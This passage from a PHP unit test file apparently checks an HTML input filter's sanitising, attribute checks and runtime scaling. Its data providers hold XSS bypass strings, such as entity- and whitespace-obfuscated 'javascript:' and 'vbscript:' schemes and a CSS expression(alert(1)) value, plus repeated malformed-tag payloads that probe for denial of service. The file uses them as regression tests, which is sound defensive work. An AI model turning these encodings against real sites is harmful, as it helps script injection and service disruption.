                '<p style="text-align: justify;"><strong>Nafta nebo baterie? Za nás jednoznačně to druhé. Před pár dny jsme si vyzvedli nový elektromobil. Nyní jej testujeme a zatím můžeme říct jedno - pozor, toto vozítko je vysoce návykové!</strong></p>',
                '<p style="text-align: justify;"><strong>Nafta nebo baterie? Za nás jednoznačně to druhé. Před pár dny jsme si vyzvedli nový elektromobil. Nyní jej testujeme a zatím můžeme říct jedno - pozor, toto vozítko je vysoce návykové!</strong></p>',
                'From generic cases',
            ],
            'tracker15673k' => [
                'string',
                '<p style="text-align: justify;"><a href="http://www.example.com" target="_blank" rel="noopener noreferrer">Auta.</a> </p>',
                '<p style="text-align: justify;"><a href="http://www.example.com" target="_blank" rel="noopener noreferrer">Auta.</a> </p>',
                'From generic cases',
            ],
            'Attribute with dash' => [
                'string',
                '<img data-value="1" />',
                '<img data-value="1" />',
                'From generic cases',
            ],
        ];

        return array_merge(self::casesGeneric(), $casesSpecific);
    }

    /**
     * Data provider for attribute values that browsers reconstruct into a `javascript:` URL.
     *
     * @return  array
     */
    public static function dangerousAttributeValues(): array
    {
        return [
            'plain javascript scheme'              => ['javascript:alert(1)'],
            'literal tab'                          => ["java\tscript:alert(1)"],
            'literal newline'                      => ["java\nscript:alert(1)"],
            'decimal LF, terminated'               => ['java&#10;script:alert(1)'],
            'decimal LF, unterminated'             => ['java&#10script:alert(1)'],
            'decimal LF, zero padded'              => ['java&#000010;script:alert(1)'],
            'hex LF, terminated'                   => ['java&#xA;script:alert(1)'],
            'hex LF, unterminated'                 => ['java&#x0Ascript:alert(1)'],
            'decimal CR, unterminated'             => ['java&#13script:alert(1)'],
            'decimal tab, unterminated'            => ['java&#09script:alert(1)'],
            'HTML5 named entity &NewLine;'         => ['java&NewLine;script:alert(1)'],
            'HTML5 named entity &Tab;'             => ['java&Tab;script:alert(1)'],
            'HTML5 named entity, mixed case value' => ['JaVa&NewLine;ScRiPt:alert(1)'],
            'vbscript with &NewLine;'              => ['vb&NewLine;script:alert(1)'],
            'livescript with decimal LF'           => ['live&#10;script:alert(1)'],
        ];
    }

    /**
     * Values that browsers decode back into a dangerous scheme must be reported by checkAttribute().
     *
     * @param   string  $value  The attribute value to check.
     *
     * @return  void
     */
    #[DataProvider('dangerousAttributeValues')]
    public function testCheckAttributeDetectsDecodedSchemes($value)
    {
        $this->assertTrue(
            InputFilter::checkAttribute(['href', $value]),
            'checkAttribute() must flag a value a browser decodes into a dangerous scheme'
        );
    }

    /**
     * Data provider for attribute values that must not be treated as dangerous.
     *
     * @return  array
     */
    public static function harmlessAttributeValues(): array
    {
        return [
            'absolute url with entity'  => ['https://example.com/a?b=1&amp;c=2'],
            'absolute url with raw amp' => ['https://example.com/a?b=1&c=2'],
            'relative path'             => ['/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf'],
            'parent path'               => ['../index.html'],
            'anchor'                    => ['#anchor'],
            'mailto'                    => ['mailto:someone@example.com'],
            'tel'                       => ['tel:+4912345678'],
            'base64 image data uri'     => ['data:image/png;base64,iVBORw0KGgo='],
            'multibyte text'            => ['Grüße &amp; Küsse'],
            'astral plane numeric ref'  => ['java&#x1F600;script-emoji.png'],
            'word javascript in text'   => ['read-more-about-javascript.html'],
        ];
    }

    /**
     * Harmless values must not be flagged by checkAttribute().
     *
     * @param   string  $value  The attribute value to check.
     *
     * @return  void
     */
    #[DataProvider('harmlessAttributeValues')]
    public function testCheckAttributeAllowsHarmlessValues($value)
    {
        $this->assertFalse(
            InputFilter::checkAttribute(['href', $value]),
            'checkAttribute() must not flag a harmless attribute value'
        );
    }

    /**
     * The `expression` check must stay limited to the style attribute.
     *
     * @return  void
     */
    public function testCheckAttributeOnlyFlagsExpressionOnStyleAttribute()
    {
        $this->assertTrue(
            InputFilter::checkAttribute(['style', 'width:expression(alert(1))']),
            'A CSS expression in a style attribute must be flagged'
        );

        $this->assertFalse(
            InputFilter::checkAttribute(['title', 'a mathematical expression']),
            'The word expression outside of a style attribute must not be flagged'
        );
    }
    /**
     * Execute a test case with clean() using custom class blocked filter settings (strips bad tags).
     *
     * @param   string  $type     The type of input
     * @param   string  $data     The input
     * @param   string  $expect   The expected result for this test.
     * @param   string  $message  The failure message identifying the source of the test case.
     *
     * @return  void
     */
    #[DataProvider('blockedClass')]
    public function testCleanWithClassAttributeBlocked($type, $data, $expect, $message)
    {
        $this->assertEquals(
            $expect,
            (new InputFilter([], ['class'], 1, 1))->clean($data, $type),
            $message
        );
    }

    /**
     * Data for the tests of the $selfCloseSingleTags property
     *
     * @return  array  The source, the result with the property set to true and the result with it set to false
     */
    public static function casesSingleTags(): array
    {
        return [
            'br'                              => ['test<br>test', 'test<br />test', 'test<br>test'],
            'self-closing br'                 => ['test<br />test', 'test<br />test', 'test<br />test'],
            'img'                             => ['<img src="a.png">', '<img src="a.png" />', '<img src="a.png">'],
            'self-closing img'                => ['<img src="a.png" />', '<img src="a.png" />', '<img src="a.png" />'],
            'self-closing img without space'  => ['<img src="a.png"/>', '<img src="a.png" />', '<img src="a.png" />'],
            'unclosed element'                => ['<p>open only', '<p />open only', '<p>open only'],
            'single tag inside an element'    => ['<div><br></div>', '<div><br /></div>', '<div><br></div>'],
            'element with a closing tag'      => ['<p>x</p><br>', '<p>x</p><br />', '<p>x</p><br>'],
            'attribute value ending in slash' => ['<a href="/x/">x</a>', '<a href="/x/">x</a>', '<a href="/x/">x</a>'],
        ];
    }

    /**
     * Tags without a closing tag are rewritten as self-closing tags by default and kept as written on request
     *
     * @param   string  $source    The HTML to filter
     * @param   string  $rewritten The expected result with $selfCloseSingleTags set to true
     * @param   string  $kept      The expected result with $selfCloseSingleTags set to false
     */
    #[DataProvider('casesSingleTags')]
    public function testSingleTagsAreKeptAsWrittenOnRequest(string $source, string $rewritten, string $kept): void
    {
        $filter = new InputFilter([], [], InputFilter::ONLY_BLOCK_DEFINED_TAGS, InputFilter::ONLY_BLOCK_DEFINED_ATTRIBUTES);

        $this->assertTrue($filter->selfCloseSingleTags, 'Single tags are rewritten by default');
        $this->assertSame($rewritten, $filter->clean($source, 'html'));

        $filter->selfCloseSingleTags = false;

        $this->assertSame($kept, $filter->clean($source, 'html'));
    }

    /**
     * Test object filtering
     */
    public function testCleanObject()
    {
        $rawInput   = '<img src="javascript:alert();" />';
        $cleanInput = '';

        $object   = new ArbitraryObject($rawInput, $rawInput, $rawInput);
        $expected = new ArbitraryObject($cleanInput, $rawInput, $rawInput);

        $filter = new InputFilter();

        $this->assertEquals($expected, $filter->clean($object));
    }

    /**
     * Payloads which triggered quadratic behaviour in cleanTags() and escapeAttributeValues().
     *
     * The complexity tests compare the runtime for an input with the runtime for an input four
     * times as large. A linear implementation needs roughly four times as long, a quadratic one
     * roughly sixteen times, so the limit in between detects a regression independent of the
     * speed of the machine.
     *
     * @return  array<string, array{0: string, 1: string}>
     */
    public static function dosPayloadProvider(): array
    {
        return [
            // Unterminated tag opens, the payload from the original report
            'unterminated tag opens (string)'  => ['<a x', 'string'],
            'unterminated tag opens (html)'    => ['<a x', 'html'],

            // Mal-formed tags: a second '<' before the first '>'
            'malformed tags'                   => ['a<b<c>', 'html'],
            'malformed tags without close'     => ['a<b<a x="1">', 'html'],

            // Nested tag opens
            'nested tag opens'                 => ['<a <b>', 'html'],

            // Well formed markup, hitting the closing tag lookup
            'plain tags'                       => ['<a>', 'html'],
            'closing tags'                     => ['</a>', 'html'],

            // Attribute parsing inside a tag
            'attributes without values'        => ['<a x x x x>', 'html'],
            'attributes with values'           => ['<a x="1" y z/ w=2>', 'html'],

            // escapeAttributeValues()
            'quoted attribute values'          => ['<a x="1">', 'html'],
            'unterminated attribute values'    => ['<a x="1', 'html'],

            // Blocked tags
            'blocked tags'                     => ['<script x', 'string'],
        ];
    }

    /**
     * @param   string  $snippet  The payload snippet which is repeated
     * @param   string  $type     The filter type to run the payload through
     */
    #[DataProvider('dosPayloadProvider')]
    public function testFilteringScalesLinearly(string $snippet, string $type): void
    {
        $small = str_repeat($snippet, self::BASE_REPETITIONS);
        $large = str_repeat($snippet, self::BASE_REPETITIONS * self::GROWTH_FACTOR);

        $smallRuntime = $this->runtime($small, $type);
        $largeRuntime = $this->runtime($large, $type);

        // Guard against a division by (almost) zero on very fast machines
        $smallRuntime = max($smallRuntime, 0.005);

        $factor = $largeRuntime / $smallRuntime;

        $this->assertLessThan(
            self::MAX_RUNTIME_FACTOR,
            $factor,
            sprintf(
                'Filtering %d KB took %.3fs and %d KB took %.3fs (factor %.1f), which indicates '
                . 'the filter is no longer linear in the length of its input.',
                \strlen($small) / 1024,
                $smallRuntime,
                \strlen($large) / 1024,
                $largeRuntime,
                $factor
            )
        );
    }

    /**
     * A one megabyte payload of unterminated tag opens, as an unauthenticated request could send
     * it to any field filtered as a string, must be filtered in well under a second.
     */
    public function testLargeMalformedPayloadIsFilteredQuickly(): void
    {
        $source = str_repeat('<a x', 256 * 1024);

        $this->assertLessThan(2.0, $this->runtime($source, 'string'));
    }

    /**
     * Measure how long filtering the given source takes.
     *
     * @param   string  $source  The string to filter
     * @param   string  $type    The filter type
     *
     * @return  float  The runtime in seconds
     */
    private function runtime(string $source, string $type): float
    {
        $filter = new InputFilter(['a', 'b'], ['href', 'x', 'y', 'z', 'w']);

        $start = microtime(true);
        $filter->clean($source, $type);

        return microtime(true) - $start;
    }
}
